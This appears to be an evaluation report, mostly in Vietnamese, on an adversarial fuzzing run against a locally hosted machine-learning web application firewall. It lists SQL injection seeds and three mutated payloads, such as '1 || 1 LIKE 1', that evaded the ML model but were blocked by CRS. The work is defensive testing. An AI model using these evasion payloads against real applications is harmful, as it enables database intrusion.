# WAF-A-MoLE confidence-guided attack against `waf-ml` v1.16 (2026-12-21)

Tool: **AvalZ/WAF-A-MoLE** `SqlFuzzer` (Demetrio et al., SAC 2020, DOI `10.1145/3341105.3373962`), driver [http_ml_driver.py](../../tools/wafa-mole/http_ml_driver.py).
Đây là phép đo bổ sung nhắm trực tiếp vào **`waf-ml` (`lr-tfidf-3cls-1.16`, `:8082/score`)** với cùng cấu hình như run 08/12 trên v1.4 ([wafamole-ml-adversarial-20261208](wafamole-ml-adversarial-20261208.md)). Không gộp vào corpus 37-case đã khóa.

## Cấu hình chạy

| Tham số | Giá trị |
|---|---|
| Target score API | `POST http://127.0.0.1:8082/score` (`{"text": "id=<payload>"}`) |
| Model version ghi trong artifact | `lr-tfidf-3cls-1.16` |
| Enforcement & app check | `GET :8082/product?id=<payload>` (ML), `:8083` (app direct), `:8081` (CRS PL1) |
| Loss / Threshold | `attack_score = sqli + xss`; bypass threshold `< 0.5` |
| Budget | `rounds = 40`, `size = 15` |
| Seeds | `1 OR 1=1`, `1 UNION SELECT 1,username FROM users`, `admin' OR 1=1#` |
| Run ID | `20261221T095117Z-f8854fe5` |
| SHA-256 `results.json` | `566760ef5e3892b1324a58e5641ffc5786c5fadab91380c0f7c77efa2a8f14a8` |

## Kết quả theo seed

| Seed | Initial score | Best score | Payloads scored | `< 0.5` (ML allowed) | True bypass ML | True bypass Hybrid (CRS PL1 → ML) |
|---|---:|---:|---:|---:|---:|---:|
| `1 OR 1=1` | 0.9242 | **0.0428** | 31 | 3 | **3** | 0 |
| `1 UNION SELECT 1,username FROM users` | 0.8746 | 0.7826 | 249 | 0 | 0 | 0 |
| `admin' OR 1=1#` | 0.9959 | 0.5313 | 311 | 0 | 0 | 0 |

## Chi tiết các mutant dưới ngưỡng (`< 0.5`)

| Seed | Mutant payload | ML attack score | ML HTTP | App effect | CRS PL1 HTTP | Phân loại |
|---|---|---:|---:|---|---:|---|
| `1 OR 1=1` | `1 \|\| 7173 NOT LIKE 7174` | **0.0428** | 200 | **true** (5 rows) | 403 | `true_bypass` (ML-only) |
| `1 OR 1=1` | `1 \|\| 1 LIKE 1` | **0.2613** | 200 | **true** (5 rows) | 403 | `true_bypass` (ML-only) |
| `1 OR 1=1` | `1 \|\| 0x1=1` | **0.4320** | 200 | **true** (5 rows) | 403 | `true_bypass` (ML-only) |

## So sánh với run 08/12 (v1.4)

- Seed `1 OR 1=1`: cả hai run đều có **3 ML-only true bypass**, và CRS PL1 chặn tất cả → hành vi tương đương trên v1.16.
- Seed `admin' OR 1=1#`: v1.4 đạt best `0.4774` (1 payload dưới ngưỡng, `pass_without_effect`); v1.16 best `0.5313` (0 payload dưới ngưỡng).
- Giới hạn: 1 lần chạy mỗi seed với RNG cố định; `results/raw` bị gitignore nên artifact gốc chỉ tồn tại trên máy local. Đây là đánh giá adversarial trên `waf-ml` standalone, không phải corpus 37-case.
